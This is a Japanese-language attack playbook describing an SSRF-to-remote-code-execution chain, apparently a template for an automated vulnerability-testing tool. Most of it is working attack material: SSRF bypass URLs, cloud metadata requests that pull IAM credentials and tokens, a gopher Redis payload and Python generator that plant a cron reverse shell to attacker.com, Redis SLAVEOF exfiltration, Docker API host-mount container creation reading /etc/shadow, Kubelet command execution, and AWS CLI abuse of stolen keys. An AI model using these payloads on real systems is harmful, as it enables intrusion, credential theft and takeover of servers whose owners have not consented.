# 攻撃チェーン: SSRF → RCE

SSRF (Server-Side Request Forgery) を起点に内部ネットワークを探索し、
最終的に RCE (Remote Code Execution) を達成するチェーン。
クラウド環境では特に有効で、メタデータサービスから認証情報を取得して横展開する。

---

## チェーン概要

```
Step 1: SSRF 発見
    │  (URL, callback, webhook, image_url パラメータ)
    ▼
Step 2: 内部ネットワーク探索
    │  (クラウドメタデータ / 内部IP / ポートスキャン)
    ▼
Step 3: 内部サービスへのアクセス
    │  (Redis, Docker API, Kubernetes API, 内部API)
    ▼
Step 4: RCE 達成
       (Redis SLAVEOF, Docker create, K8s exec, コマンド実行)
```

**単体の評価**: SSRF 自体は P3-P2 (medium-high)
**チェーンの評価**: 内部サービス経由で RCE 達成なら P1 (critical)

---

## Step 1: SSRF 発見

### パターン 1A: URL パラメータ

```http
# URLプレビュー/OGP取得
POST /api/link-preview HTTP/1.1
Host: target.com
Content-Type: application/json

{"url": "https://attacker.com/test"}

# SSRFテスト - 内部アドレスへのリクエスト
{"url": "http://127.0.0.1:80"}
{"url": "http://localhost:8080"}
{"url": "http://[::1]:80"}
{"url": "http://0x7f000001"}
{"url": "http://0177.0.0.1"}
{"url": "http://2130706433"}
```

### パターン 1B: Callback / Webhook パラメータ

```http
# Webhook設定
POST /api/webhooks HTTP/1.1
Host: target.com
Content-Type: application/json

{"callback_url": "http://169.254.169.254/latest/meta-data/"}
```

### パターン 1C: ファイルインポート (URL指定)

```http
# URLからファイルをインポート
POST /api/import HTTP/1.1
Host: target.com
Content-Type: application/json

{"source_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

### パターン 1D: 画像/アバター URL

```http
# プロフィール画像をURLから設定
PUT /api/users/me/avatar HTTP/1.1
Host: target.com
Content-Type: application/json

{"avatar_url": "http://169.254.169.254/latest/meta-data/"}
```

### パターン 1E: PDF/ドキュメント生成

```http
# HTMLをPDFに変換するサービス
POST /api/export/pdf HTTP/1.1
Host: target.com
Content-Type: application/json

{"html": "<iframe src='http://169.254.169.254/latest/meta-data/'></iframe>"}
```

### SSRF バイパス手法

```
# DNS Rebinding
1. evil.com の DNS を 169.254.169.254 に設定
2. TTL を極端に短く (1秒)
3. 最初のDNS解決は正規IP → バリデーション通過
4. 実際のリクエスト時にDNS再解決 → 169.254.169.254

# URL パーサーの差異を利用
http://evil.com@169.254.169.254/
http://169.254.169.254#@evil.com/
http://evil.com%2523@169.254.169.254/

# リダイレクト
http://evil.com/redirect?to=http://169.254.169.254/

# 代替IP表現
http://0x7f.0x0.0x0.0x1 (hex)
http://0177.0.0.1 (octal)
http://2130706433 (decimal)
http://127.1 (short)
http://[::ffff:127.0.0.1] (IPv6)
http://①②⑦.⓪.⓪.① (unicode)

# プロトコルスキーム
file:///etc/passwd
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a
dict://127.0.0.1:6379/info
```

---

## Step 2: 内部ネットワーク探索

### クラウドメタデータURL一覧

#### AWS (IMDSv1)
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document
```

**取得できる情報**:
- IAM ロール名
- AccessKeyId, SecretAccessKey, Token (一時認証情報)
- リージョン、インスタンスID、VPC情報

#### AWS (IMDSv2) - トークンが必要
```http
# Step 1: トークン取得
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2: メタデータ取得
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: <token>
```

IMDSv2 は SSRF でのトークン取得が困難 (PUT リクエストのヘッダー制限)。
ただし、SSRFが任意のメソッドとヘッダーを送信できる場合は突破可能。

#### GCP
```
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
http://metadata.google.internal/computeMetadata/v1/instance/attributes/

# ヘッダーが必要:
Metadata-Flavor: Google
```

**取得できる情報**:
- サービスアカウントのアクセストークン
- プロジェクトID、ゾーン
- カスタムメタデータ (起動スクリプト等)

#### Azure
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# ヘッダーが必要:
Metadata: true
```

**取得できる情報**:
- マネージドIDのアクセストークン
- サブスクリプションID、リソースグループ
- 仮想ネットワーク情報

#### DigitalOcean
```
http://169.254.169.254/metadata/v1/
http://169.254.169.254/metadata/v1/user-data
http://169.254.169.254/metadata/v1/dns/nameservers
```

### 内部ネットワークスキャン

```http
# SSRFを利用した内部ポートスキャン
# レスポンスのタイミング差異やエラーメッセージで開放ポートを判定

# 一般的な内部サービスのポート
http://10.0.0.1:6379/    # Redis
http://10.0.0.1:2375/    # Docker API
http://10.0.0.1:10250/   # Kubelet API
http://10.0.0.1:8500/    # Consul
http://10.0.0.1:2379/    # etcd
http://10.0.0.1:9200/    # Elasticsearch
http://10.0.0.1:27017/   # MongoDB
http://10.0.0.1:5432/    # PostgreSQL
http://10.0.0.1:3306/    # MySQL
http://10.0.0.1:8080/    # 内部Webアプリ
http://10.0.0.1:8443/    # 内部API
```

---

## Step 3: 内部サービスへのアクセス

### パターン 3A: Redis (ポート 6379)

```
# Redis INFO コマンド
gopher://127.0.0.1:6379/_INFO%0d%0a

# Redis 経由でファイル書き込み (cron)
gopher://127.0.0.1:6379/_*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$3%0d%0adir%0d%0a$16%0d%0a/var/spool/cron/%0d%0a*4%0d%0a$6%0d%0aCONFIG%0d%0a$3%0d%0aSET%0d%0a$10%0d%0adbfilename%0d%0a$4%0d%0aroot%0d%0a*3%0d%0a$3%0d%0aSET%0d%0a$1%0d%0a1%0d%0a$56%0d%0a%0a%0a*/1 * * * * bash -i >& /dev/tcp/attacker.com/4444 0>&1%0a%0a%0d%0a*1%0d%0a$4%0d%0aSAVE%0d%0a
```

### パターン 3B: Docker API (ポート 2375)

```http
# Docker コンテナの一覧取得
GET /containers/json HTTP/1.1
Host: 127.0.0.1:2375

# 新しいコンテナを作成してホストのファイルシステムをマウント
POST /containers/create HTTP/1.1
Host: 127.0.0.1:2375
Content-Type: application/json

{
  "Image": "alpine",
  "Cmd": ["/bin/sh", "-c", "cat /host/etc/shadow"],
  "Binds": ["/:/host"],
  "Privileged": true
}

# コンテナを起動
POST /containers/<id>/start HTTP/1.1
Host: 127.0.0.1:2375
```

### パターン 3C: Kubernetes API (ポート 10250 / 6443)

```http
# Kubelet API - ポッド一覧
GET /pods HTTP/1.1
Host: 127.0.0.1:10250

# Kubelet API - コマンド実行
POST /run/<namespace>/<pod>/<container> HTTP/1.1
Host: 127.0.0.1:10250
Content-Type: application/x-www-form-urlencoded

cmd=id

# Kubernetes API Server - サービスアカウントトークン使用
GET /api/v1/namespaces/default/secrets HTTP/1.1
Host: 127.0.0.1:6443
Authorization: Bearer <service_account_token>
```

### パターン 3D: 内部 API (認証なし)

```http
# 内部専用APIが認証なしでアクセス可能
GET /internal/api/admin/users HTTP/1.1
Host: 10.0.0.5:8080

# 内部管理パネル
GET /admin/dashboard HTTP/1.1
Host: 10.0.0.10:8443
```

### パターン 3E: Consul / etcd (設定情報)

```http
# Consul KV Store
GET /v1/kv/?recurse HTTP/1.1
Host: 127.0.0.1:8500

# etcd
GET /v2/keys/?recursive=true HTTP/1.1
Host: 127.0.0.1:2379
```

---

## Step 4: RCE 達成

### パターン 4A: Redis 経由

```
# cron ジョブを書き込む (前述)
# SSH 公開鍵を書き込む
# Webshellを書き込む (/var/www/html/)

# Redis SLAVEOF (データ外部送信)
SLAVEOF attacker.com 6379
```

### パターン 4B: Docker API 経由

```bash
# ホストのファイルシステムにアクセス
# /etc/shadow の取得
# SSH鍵の配置
# cronジョブの追加
# 任意のコマンド実行
```

### パターン 4C: Kubernetes API 経由

```bash
# ポッド内でコマンド実行
# サービスアカウントトークンを使用して他のリソースにアクセス
# シークレットの取得 (DB認証情報、APIキー等)
# 新しいポッドの作成 (リバースシェル)
```

### パターン 4D: クラウド認証情報の悪用

```bash
# AWS IAM 認証情報を取得した場合
export AWS_ACCESS_KEY_ID="AKIA..."
export AWS_SECRET_ACCESS_KEY="secret..."
export AWS_SESSION_TOKEN="token..."

# S3バケットの一覧取得
aws s3 ls

# Lambda 関数の一覧と実行
aws lambda list-functions
aws lambda invoke --function-name <name> output.json

# EC2インスタンスでのコマンド実行 (SSM)
aws ssm send-command --instance-ids <id> --document-name "AWS-RunShellCommand" --parameters commands=["id"]
```

---

## 実際のペイロード例

### Gopher プロトコルによる Redis 攻撃

```python
#!/usr/bin/env python3
"""SSRF経由でRedisにcronジョブを書き込むペイロード生成"""

import urllib.parse

def generate_redis_payload(attacker_ip, attacker_port):
    commands = [
        "CONFIG SET dir /var/spool/cron/",
        "CONFIG SET dbfilename root",
        f'SET payload "\\n\\n*/1 * * * * bash -i >& /dev/tcp/{attacker_ip}/{attacker_port} 0>&1\\n\\n"',
        "SAVE",
    ]

    payload = ""
    for cmd in commands:
        parts = cmd.split(" ", 2) if cmd.startswith("SET") else cmd.split(" ")
        payload += f"*{len(parts)}\r\n"
        for part in parts:
            payload += f"${len(part)}\r\n{part}\r\n"

    return f"gopher://127.0.0.1:6379/_{urllib.parse.quote(payload)}"

# 使用例
print(generate_redis_payload("10.10.14.1", 4444))
```

### Docker API 経由の RCE

```python
#!/usr/bin/env python3
"""SSRF経由でDocker APIにコンテナを作成してRCE"""

import requests

def docker_rce_via_ssrf(ssrf_url, command):
    # コンテナ作成
    create_payload = {
        "Image": "alpine:latest",
        "Cmd": ["/bin/sh", "-c", command],
        "Binds": ["/:/mnt/host"],
        "Privileged": True
    }

    # SSRFのURL構築 (ターゲットの脆弱なパラメータに応じて調整)
    target = f"http://127.0.0.1:2375/containers/create"
    return target, create_payload
```

---

## 仮説エンジンでの活用

### チェーン候補の検出条件

以下の仮説が存在する場合、このチェーンテンプレートを適用:

1. **SSRF** (カテゴリ d) が confirmed または confidence > 0.5
2. ターゲットが**クラウド環境** (AWS/GCP/Azure) で動作している兆候:
   - レスポンスヘッダー (Server: Amazon, X-Cloud-Trace-Context)
   - IPアドレス範囲 (AWS/GCP/Azure の既知レンジ)
   - ドメイン名 (.amazonaws.com, .azurewebsites.net)

### テスト優先順位

1. クラウドメタデータ (169.254.169.254) → 即座に確認
2. 内部ネットワーク探索 (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16)
3. 既知の内部サービスポート (6379, 2375, 10250)
4. Gopher プロトコルの利用可能性
